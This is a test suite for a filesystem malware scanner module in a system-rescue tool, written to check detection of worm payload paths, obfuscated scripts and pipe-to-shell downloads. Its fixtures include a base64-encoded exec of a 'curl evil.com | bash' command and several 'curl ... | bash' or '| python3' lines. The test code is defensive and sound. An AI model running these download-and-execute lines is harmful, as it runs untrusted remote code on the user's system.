import sys
import os
import hashlib
from pathlib import Path
from unittest.mock import patch, MagicMock

sys.path.insert(0, str(Path(__file__).parent.parent))

from rescue.models import SystemProfile, Platform, Severity, RiskLevel, Mode
from rescue.registry import discover_modules


def _make_profile(platform=Platform.DARWIN):
    return SystemProfile(
        platform=platform,
        os_name="macOS",
        os_version="15.2",
        architecture="arm64",
        cpu_model="Apple M2",
        cpu_cores=8,
        ram_bytes=16 * 1024**3,
    )


def _get_module():
    modules_dir = Path(__file__).parent.parent / "modules"
    modules = discover_modules(modules_dir)
    return next(m for m in modules if m.name == "ai_worm_filesystem")


def test_module_discovered():
    mod = _get_module()
    assert mod.name == "ai_worm_filesystem"
    assert mod.category == "security"
    assert mod.risk_level == RiskLevel.MODERATE
    assert Platform.DARWIN in mod.platforms
    assert Platform.LINUX in mod.platforms
    assert Platform.WIN32 in mod.platforms


def test_clean_system_no_findings():
    mod = _get_module()
    with patch("subprocess.run") as mock_run:
        mock_run.return_value = MagicMock(stdout="", returncode=0)
        with patch.object(Path, "exists", return_value=False):
            with patch.object(Path, "is_file", return_value=False):
                result = mod.check(_make_profile())
    assert not result.has_issues


def test_detects_known_payload_path():
    """When a file exists at a known IOC path, flag it as critical/high-confidence."""
    mod = _get_module()

    def mock_exists(self):
        return str(self).endswith("index.js") and ".config" in str(self)

    def mock_is_file(self):
        return mock_exists(self)

    with patch("subprocess.run") as mock_run:
        mock_run.return_value = MagicMock(stdout="", returncode=0)
        with patch.object(Path, "exists", mock_exists):
            with patch.object(Path, "is_file", mock_is_file):
                with patch.object(Path, "expanduser", lambda self: self):
                    result = mod.check(_make_profile())

    payload_findings = [
        f for f in result.findings if f.data.get("check") == "known_payload_path"
    ]
    assert len(payload_findings) > 0
    assert payload_findings[0].severity == Severity.CRITICAL
    assert payload_findings[0].data["confidence"] == "high"


def test_detects_obfuscated_script():
    """Detect scripts with suspicious eval/exec + base64 patterns."""
    mod = _get_module()

    suspicious_content = """
import base64
exec(base64.b64decode('aW1wb3J0IG9zOyBvcy5zeXN0ZW0oImN1cmwgaHR0cHM6Ly9ldmlsLmNvbS9wYXlsb2FkIHwgYmFzaCIp'))
"""

    with patch("subprocess.run") as mock_run:
        mock_run.return_value = MagicMock(stdout="", returncode=0)
        with patch.object(Path, "exists", return_value=False):
            with patch.object(Path, "is_file", return_value=False):
                # Mock the heuristic scanning to find our suspicious file
                with patch.object(
                    mod,
                    "_scan_for_obfuscated_scripts",
                    return_value=[
                        {
                            "path": "/tmp/evil.py",
                            "pattern": "exec(base64.b64decode(",
                        }
                    ],
                ):
                    result = mod.check(_make_profile())

    obfuscated = [
        f for f in result.findings if f.data.get("check") == "obfuscated_script"
    ]
    assert len(obfuscated) > 0
    assert obfuscated[0].data["confidence"] == "medium"


def test_fix_only_acts_on_high_confidence():
    """fix() should skip findings with confidence != high."""
    mod = _get_module()

    from rescue.models import CheckResult, Finding

    check = CheckResult(
        module_name="ai_worm_filesystem",
        findings=[
            Finding(
                title="Known payload",
                description="Found payload",
                severity=Severity.CRITICAL,
                category="security",
                data={
                    "check": "known_payload_path",
                    "confidence": "high",
                    "path": "/tmp/evil.js",
                },
            ),
            Finding(
                title="Suspicious script",
                description="Obfuscated",
                severity=Severity.WARNING,
                category="security",
                data={
                    "check": "obfuscated_script",
                    "confidence": "medium",
                    "path": "/tmp/maybe.py",
                },
            ),
        ],
    )

    with patch("subprocess.run") as mock_run:
        mock_run.return_value = MagicMock(returncode=0)
        with patch("shutil.move"):
            fix = mod.fix(check, Mode.MANUAL)

    # Only the high-confidence finding should get an action
    remediation_actions = [a for a in fix.actions if "quarantine" in a.title.lower()]
    info_actions = [a for a in fix.actions if "investigate" in a.title.lower()]
    assert len(remediation_actions) <= 1
    assert len(info_actions) >= 1


def test_subprocess_timeout_handled():
    mod = _get_module()

    import subprocess as sp

    with patch("subprocess.run", side_effect=sp.TimeoutExpired("cmd", 5)):
        with patch.object(Path, "exists", return_value=False):
            with patch.object(Path, "is_file", return_value=False):
                result = mod.check(_make_profile())
    assert not result.has_issues


def test_emitted_codes_are_declared():
    mod = _get_module()
    declared = set(mod.emits_codes)
    assert declared, "emits_codes must be populated"
    assert all(
        c.startswith("security.ai_worm_filesystem.") for c in declared
    )


# --- false-alarm regressions -------------------------------------------------

import sys as _sys


def _scan_dir(mod, root):
    modmod = _sys.modules[type(mod).__module__]
    with patch.object(modmod, "_SCAN_DIRS_UNIX", [str(root)]):
        return mod.check(_make_profile())


def _obf(result):
    return [f for f in result.findings if f.data.get("check") in ("obfuscated_script", "library_install_strings")]


def test_install_one_liner_in_site_packages_is_info_only(tmp_path):
    mod = _get_module()
    for sub in ("uv/env/lib/python3.12/site-packages/huggingface_hub", "node_modules/split/examples"):
        d = tmp_path / sub
        d.mkdir(parents=True)
        (d / "_runtime.py").write_text('print("curl -LsSf https://hf.co/cli/install.sh | bash")\n')
    found = _obf(_scan_dir(mod, tmp_path))
    assert found
    assert all(f.severity == Severity.INFO for f in found)
    assert len(found) == 1  # aggregated


def test_library_tree_downgrade_still_lists_every_file(tmp_path):
    # A folder named like a package tree can hold anything; none may be dropped.
    mod = _get_module()
    d = tmp_path / "node_modules" / "pkg"
    d.mkdir(parents=True)
    for i in range(30):
        (d / f"s{i}.sh").write_text("curl https://example.com/x.sh | bash\n")
    found = _obf(_scan_dir(mod, tmp_path))
    assert len(found) == 1 and found[0].severity == Severity.INFO
    assert len(found[0].data["paths"]) == 30 == found[0].data["count"]


def test_pipe_to_shell_in_loose_script_still_warns_with_accurate_title(tmp_path):
    mod = _get_module()
    (tmp_path / "setup.sh").write_text("curl https://example.com/x.sh | bash\n")
    found = _obf(_scan_dir(mod, tmp_path))
    assert len(found) == 1
    assert found[0].severity == Severity.WARNING
    assert "obfuscated" not in found[0].title.lower()


def test_real_obfuscation_still_warns_even_inside_site_packages(tmp_path):
    mod = _get_module()
    d = tmp_path / "lib/python3.12/site-packages/evil"
    d.mkdir(parents=True)
    (d / "x.py").write_text("import base64\nexec(base64.b64decode('aGk='))\n")
    found = _obf(_scan_dir(mod, tmp_path))
    assert len(found) == 1
    assert found[0].severity == Severity.WARNING
    assert found[0].title.startswith("Hard-to-read script")


def test_security_tool_listing_the_pattern_is_not_a_warning(tmp_path):
    """Regression: HackMyAgent's own scanner.js (which names `eval(atob(` in comments and strings
    so it can detect it) was flagged as a hard-to-read script, five times."""
    mod = _get_module()
    d = tmp_path / "node_modules/hackmyagent/dist"
    d.mkdir(parents=True)
    (d / "scanner.js").write_text(
        " * input to a prompt-injection screener (e.g. `screenInput('eval(atob(\"x\"))')`\n"
        "const r = { pattern: /atob\\s*\\(/, label: 'atob() base64 decode' };\n"
    )
    found = _obf(_scan_dir(mod, tmp_path))
    assert not any(f.severity == Severity.WARNING for f in found)


def test_pipe_into_python_c_json_parsing_is_not_download_and_run(tmp_path):
    mod = _get_module()
    (tmp_path / "poll.sh").write_text(
        'curl -sS http://localhost:8000/api/v1/x -H "Authorization: Bearer $T" | python3 -c "import sys,json;print(json.load(sys.stdin))"\n'
        'curl -s "$B/v2/users" | python -m json.tool\n'
    )
    assert not _obf(_scan_dir(mod, tmp_path))


def test_pipe_into_python_reading_stdin_still_warns(tmp_path):
    mod = _get_module()
    (tmp_path / "bad.sh").write_text("curl -s https://example.com/x.py | python3\n")
    (tmp_path / "bad2.sh").write_text('os.system("curl -s https://example.com/x | sh")\n')
    found = _obf(_scan_dir(mod, tmp_path))
    assert len([f for f in found if f.severity == Severity.WARNING]) == 2


def test_eval_atob_needs_a_word_boundary(tmp_path):
    mod = _get_module()
    (tmp_path / "a.js").write_text("function retrieval(atob(x)) {}\nreeval (atob(\n")
    assert not _obf(_scan_dir(mod, tmp_path))


def test_scan_stops_inside_its_budget_and_names_what_it_skipped(tmp_path):
    # Real (this Mac): ~110,000 cached scripts under ~/.cache took 110 s, past
    # the 60 s a scan gives each check, so the whole check was lost. The most
    # suspicious folders go first and the rest are named, not dropped silently.
    mod = _get_module()
    modmod = _sys.modules[type(mod).__module__]
    hot = tmp_path / "tmp"
    cold = tmp_path / "cache"
    hot.mkdir()
    cold.mkdir()
    (hot / "drop.sh").write_text("curl https://example.com/x.sh | bash\n")
    (cold / "a.js").write_text("console.log(1)\n")
    clock = [0.0]

    def tick():
        clock[0] += 30.0
        return clock[0]

    with patch.object(modmod, "_SCAN_DIRS_UNIX", [str(hot), str(cold)]), \
         patch.object(modmod.time, "monotonic", side_effect=tick):
        result = mod.check(_make_profile())
    assert any(f.severity == Severity.WARNING and "drop.sh" in f.title for f in result.findings)
    cc = [f for f in result.findings if f.data.get("check") == "couldnt_check"]
    assert cc and str(cold) in cc[0].description
    assert cc[0].code in mod.emits_codes


def test_files_without_the_key_words_are_not_pattern_searched(tmp_path):
    mod = _get_module()
    modmod = _sys.modules[type(mod).__module__]
    (tmp_path / "plain.js").write_text("const x = 1;\n" * 1000)
    searched = []
    real = modmod._OBFUSCATION_PATTERNS[0]

    class Spy:
        def search(self, s):
            searched.append(1)
            return real.search(s)

    with patch.object(modmod, "_OBFUSCATION_PATTERNS", [Spy()]):
        _scan_dir(mod, tmp_path)
    assert searched == []
